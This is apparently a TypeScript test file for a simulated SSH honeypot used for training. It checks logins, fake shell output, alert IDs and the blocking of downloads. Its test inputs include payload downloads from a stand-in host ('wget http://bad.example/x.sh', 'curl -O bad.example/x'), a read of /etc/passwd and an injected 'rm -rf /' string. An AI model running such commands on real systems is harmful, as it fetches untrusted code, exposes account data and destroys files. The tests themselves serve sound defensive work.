import { strict as assert } from "node:assert";
import {
	initialState,
	prompt,
	type SimResult,
	type SimState,
	start,
	submit,
} from "../src/lib/honeypot-sim";

const NOW = 1_000;

const run = (state: SimState, ...inputs: string[]): SimResult => {
	let result: SimResult = { state, lines: [] };
	for (const input of inputs) result = submit(result.state, input, NOW);
	return result;
};

const loggedIn = () => run(start(NOW).state, "root", "hunter2").state;
const ids = (s: SimState) => s.alerts.map((a) => a.id);
const text = (r: SimResult) => r.lines.map((l) => l.text).join("\n");

const commands: [string, RegExp][] = [
	["whoami", /^root$/m],
	["id", /uid=0\(root\)/],
	["uname -a", /Linux srv-db01 .* x86_64 GNU\/Linux/],
	["uname -m", /^x86_64$/m],
	["hostname", /^srv-db01$/m],
	["pwd", /^\/root$/m],
	["ls", /^$|\S/],
	["ls -la", /\.bashrc/],
	["cd /tmp", /^root@srv-db01:~# cd \/tmp$/m],
	["cat /etc/passwd", /^root:x:0:0/m],
	["cat /proc/cpuinfo", /model name/],
	["ps", /PID TTY/],
	["w", /load average/],
	["free", /Mem:/],
	["history", /^\s+1 {2}history$/m],
	["help", /simuleringen kender/],
	["clear", /\S/],
];

const cases: [string, () => void][] = [
	[
		"session start raises 100201",
		() => assert.deepEqual(ids(start(NOW).state), ["100201"]),
	],
	[
		"initial prompt is login:",
		() => assert.equal(prompt(initialState()), "login: "),
	],
	[
		"root/root is rejected with 100202",
		() => {
			const r = run(start(NOW).state, "root", "root");
			assert.equal(r.state.phase, "login");
			assert.match(text(r), /Login incorrect/);
			assert.deepEqual(ids(r.state), ["100201", "100202"]);
		},
	],
	[
		"other users are rejected",
		() =>
			assert.equal(
				run(start(NOW).state, "admin", "admin123").state.phase,
				"login",
			),
	],
	[
		"root/anything else is accepted with 100203",
		() => {
			const s = loggedIn();
			assert.equal(s.phase, "shell");
			assert.deepEqual(ids(s), ["100201", "100203"]);
			assert.equal(prompt(s), "root@srv-db01:~# ");
			assert.ok(s.missions.includes("login"));
		},
	],
	...commands.map(([command, expected]): [string, () => void] => [
		`${command} gives output and 100204`,
		() => {
			const r = run(loggedIn(), command);
			assert.match(text(r), expected);
			assert.equal(r.state.alerts.at(-1)?.id, "100204");
		},
	]),
	[
		"cd changes the prompt",
		() =>
			assert.equal(
				prompt(run(loggedIn(), "cd /var").state),
				"root@srv-db01:/var# ",
			),
	],
	[
		"unknown command gives command not found and 100204",
		() => {
			const r = run(loggedIn(), "nmap -sS");
			assert.match(text(r), /-bash: nmap: command not found/);
			assert.equal(r.state.alerts.at(-1)?.id, "100204");
		},
	],
	[
		"wget gives timeout, 100204 + 100205 and finishes",
		() => {
			const r = run(loggedIn(), "wget http://bad.example/x.sh");
			assert.match(
				text(r),
				/Connecting to bad\.example\.\.\. failed: Connection timed out/,
			);
			assert.match(text(r), /egress-firewall/);
			assert.deepEqual(ids(r.state).slice(-2), ["100204", "100205"]);
			assert.ok(r.finished);
			assert.ok(r.state.downloadBlocked);
		},
	],
	[
		"curl gives 100205",
		() =>
			assert.equal(
				run(loggedIn(), "curl -O bad.example/x").state.alerts.at(-1)?.id,
				"100205",
			),
	],
	[
		"missions complete in order",
		() => {
			const r = run(
				loggedIn(),
				"whoami",
				"hostname",
				"uname -m",
				"wget x.example/a",
			);
			assert.deepEqual(r.state.missions, [
				"login",
				"whoami",
				"arch",
				"download",
			]);
			assert.ok(r.finished);
		},
	],
	[
		"exit finishes the session",
		() => assert.ok(run(loggedIn(), "exit").finished),
	],
	[
		"input is never interpreted as anything but text",
		() => {
			const r = run(loggedIn(), "$(rm -rf /); `id`");
			assert.match(text(r), /command not found/);
		},
	],
	[
		"overlong input is truncated",
		() =>
			assert.ok(
				(run(loggedIn(), "a".repeat(5000)).state.history[0]?.length ?? 0) <=
					256,
			),
	],
];

const log = (line: string) => process.stdout.write(`${line}\n`);

let failed = 0;
for (const [name, fn] of cases) {
	try {
		fn();
		log(`ok   ${name}`);
	} catch (error) {
		failed++;
		log(`FAIL ${name}`);
		log(String(error));
	}
}
log(`${cases.length - failed}/${cases.length} passed`);
if (failed > 0) process.exit(1);
